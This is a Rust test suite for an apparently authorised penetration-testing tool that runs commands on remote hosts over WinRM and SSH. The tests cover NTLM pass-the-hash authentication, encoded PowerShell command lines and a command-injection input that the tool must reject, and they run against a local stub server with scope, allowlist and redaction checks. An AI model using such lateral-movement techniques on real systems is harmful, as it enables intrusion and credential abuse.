    fn envelope_matches_fixture() {
        let url = "http://dc01.corp.local:5985/wsman";
        let xml = envelope(url, ACTION_CREATE, SHELL_RESOURCE_URI, "", &create_body());
        assert!(xml.starts_with("<?xml version=\"1.0\" encoding=\"UTF-8\"?>"));
        assert!(xml.ends_with("</s:Envelope>"));
        assert!(xml.contains(&format!("xmlns:s=\"{NS_SOAP}\"")));
        assert!(xml.contains(&format!("xmlns:a=\"{NS_ADDRESSING}\"")));
        assert!(xml.contains(&format!("xmlns:w=\"{NS_WSMAN}\"")));
        assert!(xml.contains(&format!("xmlns:rsp=\"{NS_SHELL}\"")));
        assert!(xml.contains(&format!(
            "<a:Action s:mustUnderstand=\"true\">{ACTION_CREATE}</a:Action>"
        )));
        assert!(xml.contains(&format!("<a:To>{url}</a:To>")));
        assert!(xml.contains("<a:MessageID>urn:uuid:"));
        assert!(xml.contains("Name=\"WINRS_CODEPAGE\">65001"));
        assert!(xml.contains(&format!(
            "<w:ResourceURI s:mustUnderstand=\"true\">{SHELL_RESOURCE_URI}</w:ResourceURI>"
        )));
        assert_balanced(&xml);
    }

    #[test]
    fn command_envelope_carries_escaped_command_and_selectors() {
        let shell = selector("ShellId", SHELL_ID);
        let xml = envelope(
            "http://dc01:5985/wsman",
            ACTION_COMMAND,
            SHELL_RESOURCE_URI,
            &shell,
            &command_body("echo <a&b>"),
        );
        assert!(xml.contains(&format!(
            "<a:Action s:mustUnderstand=\"true\">{ACTION_COMMAND}</a:Action>"
        )));
        assert!(xml
            .contains(&format!("<w:Selector Name=\"ShellId\">{SHELL_ID}</w:Selector>")));
        assert!(xml.contains("<rsp:Command>echo &lt;a&amp;b&gt;</rsp:Command>"));
        assert_balanced(&xml);
    }

    #[test]
    fn powershell_encoding_round_trips() {
        let command = "Get-ChildItem C:\\Users | Select-Object -First 3";
        let encoded = encode_powershell(command);
        let cmdline = powershell_command(command);
        assert!(cmdline.starts_with("powershell.exe -NoLogo -NonInteractive -NoProfile -EncodedCommand "));
        assert!(cmdline.contains(&encoded));
        let decoded = ntlm_spray::base64_decode(&encoded).unwrap();
        assert_eq!(decode_utf16le(&decoded), command);
        assert_eq!(encoded, base64_encode(&{
            let mut v = Vec::new();
            for unit in command.encode_utf16() {
                v.extend_from_slice(&unit.to_le_bytes());
            }
            v
        }));
    }

    #[test]
    fn parse_receive_extracts_streams_and_state() {
        let chunk_a = base64_encode(b"hello ");
        let chunk_b = base64_encode(b"world");
        let err_chunk = base64_encode(b"warn");
        let xml = format!(
            r#"<?xml version="1.0"?>
<s:Envelope xmlns:s="{NS_SOAP}" xmlns:rsp="{NS_SHELL}">
  <s:Body>
    <rsp:ReceiveResponse>
      <rsp:Stream Name="stdout" CommandId="{COMMAND_ID}">{chunk_a}</rsp:Stream>
      <rsp:Stream Name="stderr" CommandId="{COMMAND_ID}">{err_chunk}</rsp:Stream>
      <rsp:Stream Name="stdout" CommandId="{COMMAND_ID}">{chunk_b}</rsp:Stream>
      <rsp:CommandState State="{STATE_DONE}" ExitCode="3"/>
    </rsp:ReceiveResponse>
  </s:Body>
</s:Envelope>"#
        );
        assert_balanced(&xml);
        let parsed = parse_receive(&xml);
        assert_eq!(String::from_utf8_lossy(&parsed.stdout), "hello world");
        assert_eq!(String::from_utf8_lossy(&parsed.stderr), "warn");
        assert!(parsed.done);
        assert_eq!(parsed.exit_code, Some(3));
    }

    #[test]
    fn parse_receive_handles_not_done_and_missing_exit_code() {
        let xml = format!(
            r#"<s:Envelope xmlns:s="{NS_SOAP}" xmlns:rsp="{NS_SHELL}">
  <s:Body>
    <rsp:ReceiveResponse>
      <rsp:Stream Name="stdout" CommandId="{COMMAND_ID}"></rsp:Stream>
      <rsp:CommandState State="http://schemas.microsoft.com/wbem/wsman/1/windows/shell/CommandState/Running"/>
    </rsp:ReceiveResponse>
  </s:Body>
</s:Envelope>"#
        );
        let parsed = parse_receive(&xml);
        assert!(parsed.stdout.is_empty());
        assert!(!parsed.done);
        assert_eq!(parsed.exit_code, None);
    }

    #[test]
    fn create_and_command_responses_yield_ids() {
        let create = format!(
            r#"<s:Envelope xmlns:s="{NS_SOAP}" xmlns:w="{NS_WSMAN}" xmlns:rsp="{NS_SHELL}">
  <s:Body>
    <rsp:Shell>
      <w:ResourceURI>{SHELL_RESOURCE_URI}</w:ResourceURI>
      <w:SelectorSet><w:Selector Name="ShellId">{SHELL_ID}</w:Selector></w:SelectorSet>
    </rsp:Shell>
  </s:Body>
</s:Envelope>"#
        );
        assert_eq!(shell_id_from_create(&create).as_deref(), Some(SHELL_ID));
        let command = format!(
            r#"<s:Envelope xmlns:s="{NS_SOAP}" xmlns:rsp="{NS_SHELL}">
  <s:Body>
    <rsp:CommandResponse><rsp:CommandId>{COMMAND_ID}</rsp:CommandId></rsp:CommandResponse>
  </s:Body>
</s:Envelope>"#
        );
        assert_eq!(element_text(&command, "CommandId").as_deref(), Some(COMMAND_ID));
    }

    #[test]
    fn type1_message_is_well_formed() {
        let t1 = ntlm_spray::build_type1();
        assert_eq!(&t1[..8], b"NTLMSSP\0");
        assert_eq!(u32::from_le_bytes(t1[8..12].try_into().unwrap()), 1);
        assert_eq!(t1.len(), 16);
        assert!(base64_encode(&t1).len() > 8);
    }

    #[test]
    fn type3_from_password_and_from_nthash_agree() {
        let nthash: [u8; 16] = hex::decode("8846f7eaee8fb117ad06bdd830b7586c")
            .unwrap()
            .try_into()
            .unwrap();
        let challenge = [1u8; 8];
        let blob = vec![7u8; 32];
        let from_password = ntlm_spray::build_type3("ops", STUB_DOMAIN, "password", &challenge, &blob);
        let v2 = ntlm_spray::ntlmv2_hash_with_key("ops", STUB_DOMAIN, &nthash);
        let from_hash = ntlm_spray::build_type3_v2("ops", STUB_DOMAIN, &v2, &challenge, &blob);
        assert_eq!(from_password, from_hash);
    }

    #[test]
    fn ssh_argv_key_mode() {
        let argv = ssh_argv(
            "ops",
            "10.0.0.7",
            2222,
            "id -u",
            &SshAuth::Key {
                path: "/keys/ops.pem".into(),
            },
        );
        assert!(argv.windows(2).any(|w| w[0] == "-i" && w[1] == "/keys/ops.pem"));
        assert!(argv.windows(2).any(|w| w[0] == "-o" && w[1] == "BatchMode=yes"));
        assert!(argv.windows(2).any(|w| w[0] == "-p" && w[1] == "2222"));
        assert!(argv
            .windows(2)
            .any(|w| w[0] == "-o" && w[1] == "StrictHostKeyChecking=no"));
        assert_eq!(argv[argv.len() - 2], "ops@10.0.0.7");
        assert_eq!(argv.last().unwrap(), "id -u");
        assert!(!argv.contains(&"PreferredAuthentications=password".to_string()));
    }

    #[test]
    fn ssh_argv_password_mode() {
        let argv = ssh_argv(
            "ops",
            "10.0.0.7",
            22,
            "id",
            &SshAuth::Password {
                passfile: "/tmp/pw".into(),
            },
        );
        assert!(argv
            .windows(2)
            .any(|w| w[0] == "-o" && w[1] == "PreferredAuthentications=password"));
        assert!(argv
            .windows(2)
            .any(|w| w[0] == "-o" && w[1] == "NumberOfPasswordPrompts=1"));
        assert!(!argv.contains(&"BatchMode=yes".to_string()));
        assert!(!argv.iter().any(|a| a == "-i"));
        assert_eq!(argv[argv.len() - 2], "ops@10.0.0.7");
        assert_eq!(argv.last().unwrap(), "id");
    }

    #[test]
    fn output_cap_truncates_on_char_boundaries() {
        let ascii = "x".repeat(1_000);
        assert_eq!(cap_str(&ascii, 100).len(), 100);
        assert_eq!(cap_str(&ascii, 2_000), ascii);
        let multibyte = "é".repeat(100);
        let cut = cap_str(&multibyte, 101);
        assert!(cut.as_bytes().len() <= 101);
        assert!(std::str::from_utf8(cut.as_bytes()).is_ok());
        assert_eq!(cut.chars().count(), 50);
    }

    #[test]
    fn auth_header_is_redacted_in_evidence() {
        assert_eq!(redact_auth("NTLM"), "NTLM");
        assert_eq!(redact_auth("NTLM TlRMTVNTAAA="), "NTLM <redacted>");
    }

    fn ctx_with_allowlist(names: &[&str]) -> ToolCtx {
        use lantern_core::budget::Budget;
        use lantern_core::config::{Config, Paths};
        use lantern_core::scope::Scope;
        use lantern_core::storage::Db;
        use std::sync::Arc;

        let root = crate::tools::test_root("lateral");
        let _ = std::fs::remove_dir_all(&root);
        let mut config = Config::load().unwrap();
        config.paths = Paths::new(root);
        config.paths.ensure().unwrap();
        config.allowlist = names.iter().map(|s| s.to_string()).collect();
        let db = Db::open(&config.paths.db()).unwrap();
        let budget = Budget::new(config.data_cap_bytes, 0);
        let scope = Scope::parse("0.0.0.0/0, ::0/0, localhost").unwrap();
        let flow_id = format!("flw_lateral_{}", std::process::id());
        let _ = db.create_flow(
            &flow_id,
            "example.com",
            "example.com",
            &json!({"test": true}),
        );
        ToolCtx::new(
            Arc::new(config),
            Arc::new(db),
            Arc::new(budget),
            Arc::new(scope),
            Some(flow_id),
            true,
        )
        .unwrap()
    }

    #[tokio::test]
    async fn hostile_inputs_are_rejected() {
        let ctx = ctx_with_allowlist(&["ssh", "sshpass"]);
        let base = json!({
            "authorization": "ERO-2026-114",
            "target_host": "127.0.0.1",
            "transport": "winrm",
            "user": "CORP\\ops",
            "password": "Pw!",
            "command": "whoami"
        });
        let short_auth = {
            let mut c = base.clone();
            c["authorization"] = json!("ab");
            c
        };
        let err = LateralExec.execute(short_auth, &ctx).await.unwrap_err();
        assert!(err.to_string().contains("authorization"), "{err}");

        for bad in ["http://dc01", "dc01 corp", "dc01/x", "dc..01", "dc01."] {
            let mut c = base.clone();
            c["target_host"] = json!(bad);
            let err = LateralExec.execute(c, &ctx).await.unwrap_err();
            assert!(err.to_string().contains("target_host"), "{bad}: {err}");
        }

        let mut control_cmd = base.clone();
        control_cmd["command"] = json!("whoami\nnet user");
        let err = LateralExec.execute(control_cmd, &ctx).await.unwrap_err();
        assert!(err.to_string().contains("control character"), "{err}");

        let mut long_cmd = base.clone();
        long_cmd["command"] = json!("a".repeat(MAX_COMMAND_LEN + 1));
        let err = LateralExec.execute(long_cmd, &ctx).await.unwrap_err();
        assert!(err.to_string().contains("8192"), "{err}");

        let mut bad_transport = base.clone();
        bad_transport["transport"] = json!("smb");
        let err = LateralExec.execute(bad_transport, &ctx).await.unwrap_err();
        assert!(err.to_string().contains("unknown transport"), "{err}");

        let mut bad_hash = base.clone();
        bad_hash.as_object_mut().unwrap().remove("password");
        bad_hash["nthash"] = json!("zz");
        let err = LateralExec.execute(bad_hash, &ctx).await.unwrap_err();
        assert!(err.to_string().contains("32 hex"), "{err}");

        let mut ssh_hash = base.clone();
        ssh_hash["transport"] = json!("ssh");
        ssh_hash.as_object_mut().unwrap().remove("password");
        ssh_hash["nthash"] = json!("8846f7eaee8fb117ad06bdd830b7586c");
        let err = LateralExec.execute(ssh_hash, &ctx).await.unwrap_err();
        assert!(err.to_string().contains("winrm transport"), "{err}");

        let mut no_cred = base.clone();
        no_cred.as_object_mut().unwrap().remove("password");
        let err = LateralExec.execute(no_cred, &ctx).await.unwrap_err();
        assert!(err.to_string().contains("exactly one credential"), "{err}");

        let mut control_user = base.clone();
        control_user["user"] = json!("ops\u{0}");
        let err = LateralExec.execute(control_user, &ctx).await.unwrap_err();
        assert!(err.to_string().contains("user contains control"), "{err}");
    }

    #[tokio::test]
    async fn ssh_transport_is_gated_on_the_allowlist() {
        let ctx = ctx_with_allowlist(&["nmap"]);
        let out = LateralExec
            .execute(
                json!({
                    "authorization": "ERO-2026-114",
                    "target_host": "127.0.0.1",
                    "transport": "ssh",
                    "user": "ops",
                    "password": "pw",
                    "command": "id"
                }),
                &ctx,
            )
            .await
            .unwrap();
        assert!(!out.ok, "{}", out.summary);
        assert!(out.summary.contains("LANTERN_ALLOWLIST"), "{}", out.summary);
    }

    #[tokio::test]
    async fn ssh_password_auth_needs_sshpass() {
        let ctx = ctx_with_allowlist(&["ssh"]);
        if crate::exec::binary_installed("sshpass", &ctx.config.restricted_path) {
            return;
        }
        let out = LateralExec
            .execute(
                json!({
                    "authorization": "ERO-2026-114",
                    "target_host": "127.0.0.1",
                    "transport": "ssh",
                    "user": "ops",
                    "password": "pw",
                    "command": "id"
                }),
                &ctx,
            )
            .await
            .unwrap();
        assert!(!out.ok, "{}", out.summary);
        assert!(out.summary.contains("sshpass"), "{}", out.summary);
    }

    fn stub_type2() -> Vec<u8> {
        let target_name: Vec<u8> = STUB_DOMAIN
            .encode_utf16()
            .flat_map(u16::to_le_bytes)
            .collect();
        let flags = u32::from_le_bytes([
            0x01, 0x82, 0x08, 0xa2,
        ]);
        let mut info = Vec::new();
        for (id, value) in [(2u16, target_name.as_slice()), (7u16, &STUB_TIMESTAMP[..]), (0u16, &[][..])] {
            info.extend_from_slice(&id.to_le_bytes());
            info.extend_from_slice(&(value.len() as u16).to_le_bytes());
            info.extend_from_slice(value);
        }
        let mut m = Vec::new();
        m.extend_from_slice(b"NTLMSSP\0");
        m.extend_from_slice(&2u32.to_le_bytes());
        m.extend_from_slice(&(target_name.len() as u16).to_le_bytes());
        m.extend_from_slice(&(target_name.len() as u16).to_le_bytes());
        m.extend_from_slice(&0u32.to_le_bytes());
        m.extend_from_slice(&flags.to_le_bytes());
        m.extend_from_slice(&STUB_CHALLENGE);
        m.extend_from_slice(&[0u8; 8]);
        m.extend_from_slice(&(info.len() as u16).to_le_bytes());
        m.extend_from_slice(&0u16.to_le_bytes());
        m.extend_from_slice(&0u32.to_le_bytes());
        let name_pos = m.len() as u32;
        m[16..20].copy_from_slice(&name_pos.to_le_bytes());
        m.extend_from_slice(&target_name);
        let info_pos = m.len() as u32;
        m[44..48].copy_from_slice(&info_pos.to_le_bytes());
        m.extend_from_slice(&info);
        m
    }

    static STUB_RECV_COUNT: AtomicU64 = AtomicU64::new(0);

    fn soap_wrap(body: &str) -> String {
        format!(
            r#"<?xml version="1.0"?>
<s:Envelope xmlns:s="{NS_SOAP}" xmlns:w="{NS_WSMAN}" xmlns:rsp="{NS_SHELL}">
  <s:Body>{body}</s:Body>
</s:Envelope>"#
        )
    }

    fn http_response(status_line: &str, content_type: &str, body: &str) -> String {
        format!(
            "HTTP/1.1 {status_line}\r\nContent-Type: {content_type}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        )
    }

    fn http_401_challenge(token_type2: &str) -> String {
        format!(
            "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM {token_type2}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
        )
    }

    async fn spawn_winrm_stub() -> (u16, tokio::task::JoinHandle<()>) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        STUB_RECV_COUNT.store(0, Ordering::SeqCst);
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let handle = tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                tokio::spawn(async move {
                    let mut buf = [0u8; 16_384];
                    loop {
                        let mut raw = Vec::new();
                        loop {
                            let n = sock.read(&mut buf).await.unwrap_or(0);
                            if n == 0 {
                                return;
                            }
                            raw.extend_from_slice(&buf[..n]);
                            if raw.windows(4).any(|w| w == b"\r\n\r\n") {
                                break;
                            }
                        }
                        let text = String::from_utf8_lossy(&raw).to_string();
                        let header_end = text.find("\r\n\r\n").unwrap() + 4;
                        let content_length: usize = text
                            .lines()
                            .find(|l| l.to_ascii_lowercase().starts_with("content-length:"))
                            .and_then(|l| {
                                l.split(':').nth(1).and_then(|v| v.trim().parse().ok())
                            })
                            .unwrap_or(0);
                        let mut body = raw[header_end..].to_vec();
                        while body.len() < content_length {
                            let n = sock.read(&mut buf).await.unwrap_or(0);
                            if n == 0 {
                                break;
                            }
                            body.extend_from_slice(&buf[..n]);
                        }
                        let body_text = String::from_utf8_lossy(&body).to_string();
                        let auth = text
                            .lines()
                            .find(|l| l.to_ascii_lowercase().starts_with("authorization:"))
                            .unwrap_or("")
                            .to_string();
                        let token = auth
                            .split_once(':')
                            .map(|(_, v)| v.trim())
                            .and_then(|v| v.strip_prefix("NTLM "))
                            .map(|v| v.trim().to_string());
                        let response = match token {
                            None => http_401_challenge(&base64_encode(&stub_type2())),
                            Some(token) => {
                                let raw_msg = match ntlm_spray::base64_decode(&token) {
                                    Ok(m) => m,
                                    Err(_) => {
                                        let _ = sock
                                            .write_all(http_401_challenge(&base64_encode(&stub_type2())).as_bytes())
                                            .await;
                                        return;
                                    }
                                };
                                let msg_type = u32::from_le_bytes(
                                    raw_msg[8..12].try_into().unwrap(),
                                );
                                match msg_type {
                                    1 => http_401_challenge(&base64_encode(&stub_type2())),
                                    3 => {
                                        let action = if body_text.contains("transfer/Create") {
                                            "create"
                                        } else if body_text.contains("transfer/Command") {
                                            "command"
                                        } else if body_text.contains("shell/Receive") {
                                            "receive"
                                        } else if body_text.contains("shell/Signal") {
                                            "signal"
                                        } else {
                                            "delete"
                                        };
                                        let soap = match action {
                                            "create" => soap_wrap(&format!(
                                                r#"<rsp:Shell><w:ResourceURI>{SHELL_RESOURCE_URI}</w:ResourceURI><w:SelectorSet><w:Selector Name="ShellId">{SHELL_ID}</w:Selector></w:SelectorSet></rsp:Shell>"#
                                            )),
                                            "command" => soap_wrap(&format!(
                                                r#"<rsp:CommandResponse><rsp:CommandId>{COMMAND_ID}</rsp:CommandId></rsp:CommandResponse>"#
                                            )),
                                            "receive" => {
                                                let n =
                                                    STUB_RECV_COUNT.fetch_add(1, Ordering::SeqCst);
                                                if n == 0 {
                                                    soap_wrap(&format!(
                                                        r#"<rsp:ReceiveResponse><rsp:Stream Name="stdout" CommandId="{COMMAND_ID}">{}</rsp:Stream><rsp:Stream Name="stderr" CommandId="{COMMAND_ID}">{}</rsp:Stream><rsp:CommandState State="http://schemas.microsoft.com/wbem/wsman/1/windows/shell/CommandState/Running"/></rsp:ReceiveResponse>"#,
                                                        base64_encode(b"CORP\\o"),
                                                        base64_encode(b"warn")
                                                    ))
                                                } else {
                                                    soap_wrap(&format!(
                                                        r#"<rsp:ReceiveResponse><rsp:Stream Name="stdout" CommandId="{COMMAND_ID}">{}</rsp:Stream><rsp:CommandState State="{STATE_DONE}" ExitCode="0"/></rsp:ReceiveResponse>"#,
                                                        base64_encode(b"ps\n")
                                                    ))
                                                }
                                            }
                                            _ => soap_wrap(""),
                                        };
                                        http_response("200 OK", "application/soap+xml;charset=UTF-8", &soap)
                                    }
                                    _ => http_response("401 Unauthorized", "", ""),
                                }
                            }
                        };
                        let _ = sock.write_all(response.as_bytes()).await;
                        let _ = sock.shutdown().await;
                        return;
                    }
                });
            }
        });
        (port, handle)
    }

    #[tokio::test]
    async fn winrm_sequence_runs_against_a_stub_server() {
        let ctx = ctx_with_allowlist(&[]);
        let (port, server) = spawn_winrm_stub().await;
        let out = LateralExec
            .execute(
                json!({
                    "authorization": "ERO-2026-114",
                    "target_host": "127.0.0.1",
                    "transport": "winrm",
                    "user": "CORP\\ops",
                    "password": STUB_PASSWORD,
                    "command": "whoami",
                    "port": port
                }),
                &ctx,
            )
            .await
            .unwrap();
        server.abort();

        assert!(out.ok, "{}", out.summary);
        assert_eq!(out.data["exit_code"], 0);
        assert_eq!(out.data["stdout"], "CORP\\ops\n");
        assert_eq!(out.data["stderr"], "warn");
        assert_eq!(out.data["user"], "CORP\\ops");
        assert_eq!(out.data["port"], port);
        let evidence = out.data["evidence_ids"].as_array().unwrap();
        assert!(
            evidence.len() >= 9,
            "create/command/receive x2/signal/delete each leave an authenticated leg plus a 401 challenge leg: {:?}",
            out.summary
        );
        let flow = ctx.flow_id.clone().unwrap();
        let rows = ctx.db.traffic_for_flow(&flow, 1_000).unwrap();
        let mine = rows
            .iter()
            .filter(|r| r.url.contains(&format!("127.0.0.1:{port}")))
            .count();
        assert!(mine >= evidence.len(), "{mine} rows vs {:?}", evidence);
        let challenge_leg = rows.iter().any(|r| {
            r.url.contains(&format!("127.0.0.1:{port}")) && r.status == 401
        });
        assert!(challenge_leg, "the 401 NTLM challenge legs must be captured");
        let auth_header = rows
            .iter()
            .find(|r| r.url.contains(&format!("127.0.0.1:{port}")) && r.status == 200)
            .map(|r| r.request_headers.to_string())
            .unwrap_or_default();
        assert!(
            !auth_header.contains(STUB_PASSWORD),
            "the password must never appear in captured headers: {auth_header}"
        );
    }
}
